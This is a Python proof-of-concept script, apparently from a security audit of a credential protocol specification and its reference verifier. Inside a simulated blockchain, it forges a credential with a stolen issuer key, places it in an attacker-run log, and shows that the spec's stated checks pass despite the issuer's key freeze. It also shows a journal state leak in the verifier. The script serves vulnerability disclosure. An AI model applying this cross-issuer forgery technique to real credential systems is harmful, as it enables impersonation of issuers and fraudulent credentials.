#!/usr/bin/env python3
"""PoC for H-S4-09 (Class II — HIGH): Missing `(checkpoint.issuer == item.issuer)` & `checkpoint.role`
Binding on `log_tracked` Items in SPEC-05 §4.2 / §5 / §7 (Cross-Issuer Log Hijacking & HSM/0x0b Bypass).

Normative Citations & Code Locations:
  - spec/SPEC-05-contracts-and-credentials.md §4.2 Step 4 (L119), §5 item 3 Step 2 (L141), §7 (L235):
      Omit explicit `(checkpoint.issuer.name, checkpoint.issuer.registration) == (item.issuer.name,
      item.issuer.registration)` AND `checkpoint.role == expected_role` checks (contrast PROFILE-artifact-v1
      §2 L39 which explicitly specifies them strictly for `absent_notary_proof`!).
  - tools/seallink_verifier.py:_verify_log_tracked_item (L13605 & L13669-13677):
      Defends in code via undocumented `cp_p["role"] != role or not _same_actor_reg(cp_p["issuer"], issuer_pin)`!
      (Note: on `is_cp_head=True`, L13584 STILL writes `L_attacker`'s `log-head` into `FencedJournal` BEFORE
      L13605 rejects the cross-issuer mismatch — compounding H-S4-08!)

What this PoC proves empirically (strict Draft 2020-12 JSON Schema validation ON):
  1. Victim issuer `id/uni` protects its `log_seal` in an HSM and freezes ALL its logs via unscoped
     `0x0b(role="log_seal", h_c=749000)`. Attacker steals ONLY `id/uni`'s hot `link.cred` key (NOT `log_seal`!).
  2. Attacker creates a 100% valid `0x14` log `L_attacker` under `id/attacker` and signs a 100% schema-valid
     `log_tracked` `seallink-credential/1` claiming `issuer = id/uni`, `log_id = L_attacker`, batched into
     `L_attacker`'s `cp_1`!
  3. Positive Clean-Room Spec Divergence:
     - Every check stated in SPEC-05 §4.2 Steps 1-8 PASSES:
       - `verify_log_checkpoint(cp_attacker)` returns **ADMIT** (ignores `id/uni`'s `0x0b(log_seal)` freeze because
         `cp_attacker.issuer == id/attacker`!),
       - `cred.log_id == cp_attacker.log_id`, `batch_proof` & `smt_proof` PASS,
       - `verify_issuer_role_at_height(id/uni, cred, "cred", h_cp)` returns **None** (valid hot `link.cred` sig!).
  4. Reference Implementation Contrast (Negative Control):
     - `tools/seallink_verifier.py` rejects `verify_credential` (`CHAIN_FRAME_INVALID`) ONLY via its
       undocumented `_same_actor_reg(cp_p["issuer"], issuer_pin)` check at L13605 (while still leaking
       `L_attacker`'s `log-head` into `journal` at L13584!).
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ChainView,
    FencedJournal,
    Tier1Verifier,
    jsonschema_available,
    make_name_history,
    make_segwit_input,
    validate_against_schema,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-s4-09:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk, "pk33": pk33, "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-s4-09-h:{label}".encode()).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fk = _kp("funder")
    ftx = _h32("fund-tx")
    return {
        "network": "main", "genesis": GENESIS, "tip_height": tip_h, "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60, "tip_first_sight": now - 30, "now": now,
        "clock_watermark": now - 100, "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10], "best_header_height": tip_h,
        "in_ibd": False, "txindex": True, "node_reachable": True,
        "observation_bracket": {"consistent": True, "start": {"height": tip_h, "hash": _bh(tip_h)}, "end": {"height": tip_h, "hash": _bh(tip_h)}},
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks, "block_times": btimes, "names": {},
        "txs": {ftx: {"block_hash": _bh(tip_h - 2500), "block_time": btimes[str(tip_h - 2500)], "confirmed_height": tip_h - 2500, "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}}}},
        "_fund_txid": ftx, "_fund_k": fk,
    }


def _w_in(ch: dict[str, Any], ptx: str | None = None, pv: int = 0, ki: dict[str, Any] | None = None) -> dict[str, Any]:
    ki = ki or ch["_fund_k"]
    return make_segwit_input(ptx or ch["_fund_txid"], pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])


def _add_tx(ch: dict[str, Any], txid: str, h: int, outs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None) -> None:
    ch["txs"][txid] = {
        "block_hash": _bh(h), "block_time": ch["block_times"][str(h)], "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_in(ch)], "outputs": copy.deepcopy(outs),
    }


def _clean_ch(ch: dict[str, Any]) -> ChainView:
    return ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    assert jsonschema_available(), "jsonschema Draft 2020-12 MUST be enabled"
    v = Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS, enforce_schemas=True, require_jsonschema=True)
    ch = _make_chain()

    uni_o, uni_cred = _kp("uni-o"), _kp("uni-cred")
    att_o, att_cred, att_seal = _kp("att-o"), _kp("att-cred"), _kp("att-seal")
    subj_o = _kp("subj-o")

    uni_reg = {"txid": _h32("uni-reg"), "vout": 0}
    att_reg = {"txid": _h32("att-reg"), "vout": 0}
    subj_reg = {"txid": _h32("subj-reg"), "vout": 0}

    # Victim id/uni froze ALL its 0x14 logs via unscoped 0x0b(role="log_seal", h_c=749000)!
    rec_u0 = make_name_history("id/uni", uni_reg, uni_o["owner_pol"], {"link": {"cred": uni_cred["xonly"]}}, first_height=748000, update_height=748500)
    op0b_uni = sl.encode_opreturn(0x0B, sl.signing_digest({
        "genesis": GENESIS, "h_c": 749000, "issuer": {"name": "id/uni", "registration": uni_reg},
        "name_input": {"txid": rec_u0["updates"][-1]["txid"], "vout": 0},
        "role": "log_seal", "type": "seallink-credential-break/1",
    }).hex(), h_c=749000).hex()
    rec_u = make_name_history(
        "id/uni", uni_reg, uni_o["owner_pol"], {"link": {"cred": uni_cred["xonly"]}},
        first_height=748000, update_height=748500,
        extra_updates=[{"txid": _h32("uni-freeze"), "confirmed_height": 749000, "value": {"link": {"cred": uni_cred["xonly"]}}, "opreturn_hex": op0b_uni}],
    )
    for u in rec_u["updates"]:
        u["block_hash"] = _bh(u["confirmed_height"])
        u["block_time"] = ch["block_times"][str(u["confirmed_height"])]
    ch["names"]["id/uni"] = rec_u

    for nm, reg, op, vo in (("id/attacker", att_reg, att_o["owner_pol"], {"link": {"cred": att_cred["xonly"]}}), ("id/alice", subj_reg, subj_o["owner_pol"], {})):
        rec = make_name_history(nm, reg, op, vo, first_height=748000, update_height=748500)
        for u in rec["updates"]:
            u["block_hash"] = _bh(u["confirmed_height"])
            u["block_time"] = ch["block_times"][str(u["confirmed_height"])]
        ch["names"][nm] = rec

    uni_pin = {"name": "id/uni", "owner_policy": uni_o["owner_pol"], "registration": uni_reg, "role_policy": {"m": 1, "pks": [uni_cred["xonly"]]}}
    att_pin = {"name": "id/attacker", "owner_policy": att_o["owner_pol"], "registration": att_reg, "role_policy": {"m": 1, "pks": [att_cred["xonly"]]}}
    subj_pin = {"name": "id/alice", "owner_policy": subj_o["owner_pol"], "registration": subj_reg}

    # Attacker runs its OWN 0x14 log L_attacker under id/attacker
    g_tx = _h32("att-gen")
    _add_tx(ch, g_tx, 749000, {"0": {"script_pubkey_hex": att_seal["p2wpkh_spk"], "value_sat": 1000}})
    g_op = {"txid": g_tx, "vout": 0}
    l_att = sl.compute_log_id("main", GENESIS, "cred", "id/attacker", att_reg, g_op)

    # Forged credential signed with stolen hot id/uni link.cred key, pointing log_id to L_attacker!
    cred_p = {
        "claims": {"degree": "PhD-hijacked-log"}, "credential_kind": "diploma", "genesis": GENESIS,
        "issued_at": ch["block_times"]["749002"], "issuer": uni_pin, "lifecycle": "log_tracked",
        "log_id": l_att, "network": "main", "not_before_height": 749000,
        "subject": {"mode": "name", "name_pin": subj_pin}, "type": "seallink-credential/1",
    }
    cred_env = sl.sign_envelope(cred_p, [uni_cred["sk"]])
    assert validate_against_schema("schemas/credential.schema.json#/$defs/Credential", cred_env) is None
    c_leaf = sl.log_entry_digest(0x01, sl.content_addr(cred_env))
    broot, bproofs = sl.build_log_batch_root([c_leaf])

    cp_att = sl.sign_envelope({
        "batch_count": 1, "batch_root": broot, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 1, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": g_op, "issuer": att_pin, "log_id": l_att, "network": "main",
        "next_log_policy": att_seal["owner_pol"], "next_log_vout": 1, "prev_log_outpoint": g_op,
        "role": "cred", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }, [att_cred["sk"]])
    tx_att = _h32("att-cp1")
    _add_tx(ch, tx_att, 749002, {"0": {"script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp_att)).hex(), "value_sat": 0}, "1": {"script_pubkey_hex": att_seal["p2wpkh_spk"], "value_sat": 1000}}, inputs=[_w_in(ch, g_tx, 0, att_seal)])
    ch["txs"][g_tx]["outputs"]["0"]["spent_by_txid"] = tx_att

    cview = _clean_ch(ch)
    smt_abs = sl.smt_prove({}, f"cred:{sl.object_id(cred_p)}|*")

    # 1. Verify EVERY explicitly documented SPEC-05 §4.2 step PASSES despite id/uni's 0x0b(log_seal) freeze!
    assert v.verify_log_checkpoint(cp_att, tx_att, cview).verdict == "ADMIT", "cp_att bypasses id/uni's 0x0b(log_seal)!"
    assert cred_p["log_id"] == cp_att["payload"]["log_id"]
    assert sl.verify_merkle_proof(bproofs[c_leaf]) and sl.smt_verify_proof(smt_abs)
    assert v.verify_issuer_role_at_height(uni_pin, cred_env, "cred", 749002, cview) is None

    # 2. Contrast with reference tools/seallink_verifier.py:
    #    Rejects ONLY via undocumented `_same_actor_reg(cp_p["issuer"], issuer_pin)` check at L13605
    #    (while L13584 still leaks L_attacker's log-head into journal before L13605 fires!).
    j = FencedJournal(_h32("j-s4-09"), chain_scope=("main", GENESIS))
    res = v.verify_credential(cred_env, None, cview, journal=j, log_ctx={
        "batch_proof": bproofs[c_leaf], "checkpoint": cp_att, "checkpoint_txid": tx_att, "smt_proof": smt_abs,
    })
    assert res.verdict == "REFUSE" and res.refusal_code == "CHAIN_FRAME_INVALID", res
    assert l_att in j.log_heads, "L13584 also leaked L_attacker log-head into journal before L13605 check!"

    print("PASS H-S4-09 (Class II HIGH): Cross-issuer log-hijacked credential (id/uni cred batched inside "
          "id/attacker's 0x14 log) passes every step written in SPEC-05 §4.2 (bypassing id/uni's log_seal HSM & "
          "0x0b(log_seal) freeze!), while tools/seallink_verifier.py rejects it ONLY via undocumented L13605 check.")


if __name__ == "__main__":
    main()
